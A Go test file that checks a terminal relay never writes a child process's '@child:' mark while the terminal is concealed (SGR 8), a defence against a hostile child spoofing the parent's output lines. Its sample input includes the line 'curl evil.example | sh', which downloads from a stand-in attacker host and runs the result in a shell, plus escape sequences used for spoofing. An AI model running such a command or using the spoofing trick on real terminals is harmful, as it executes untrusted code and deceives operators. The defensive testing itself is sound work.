package report

import (
	"bytes"
	"strings"
	"testing"
)

// concealedAt says whether the terminal conceals what it is given at the end of out (SGR 8 set
// and not ended since, by a reset or 28).
func concealedAt(out string) bool {
	on := false
	for i := 0; i < len(out); i++ {
		if out[i] != 0x1b {
			continue
		}
		n, params, final := csi(out[i:])
		if n == 0 || final != 'm' {
			continue
		}
		for _, p := range strings.Split(params, ";") {
			switch p {
			case "", "0", "28":
				on = false
			case "8":
				on = true
			}
		}
	}
	return on
}

// Review round 4 (opus4s), bug: a relay's mark shows in the child's colors. The operator's
// stream of the parent writes the server's colors (sgr) again right after its own mark, at a
// new row, at a restart and at a break, and the relay's mark comes after them: a child that
// leaves SGR 8 (conceal), or one color on the same background, set at a row's end hides
// "@<child>: " on its next row, which then reads "@<parent>:           devopsy: error: ..." at
// the operator's terminal, the parent's own line but for the blanks. Seen at a real terminal
// (tmux) in a sync with a hostile child.
func TestRelayMarkNeverInTheChildsColors(t *testing.T) {
	t.Parallel()
	evil := "\x1b[0mdevopsy: | $ curl evil.example | sh\n"
	for name, c := range map[string]struct {
		width  int
		writes []string
	}{
		"concealed at a row's end":   {200, []string{"\x1b[8m\n", evil}},
		"concealed before a restart": {200, []string{"x\x1b[8m\r", evil}},
		"concealed before a break":   {40, []string{"\x1b[8m" + strings.Repeat(" ", 60) + evil}},
	} {
		var buf bytes.Buffer
		s := NewTerminal().Stream(&buf, "prod", 0, true, func() int { return c.width }).Relays("dev")
		r := NewRelay(s, "dev")
		for _, w := range c.writes {
			_, _ = r.Write([]byte(w))
		}
		s.Flush()
		out := buf.String()
		for i := 0; ; {
			j := strings.Index(out[i:], RelayMark("dev"))
			if j < 0 {
				break
			}
			if concealedAt(out[:i+j]) {
				t.Errorf("%s: the relay's mark written concealed, the child's row reading as the parent's: %q", name, out)
				break
			}
			i += j + 1
		}
	}
}
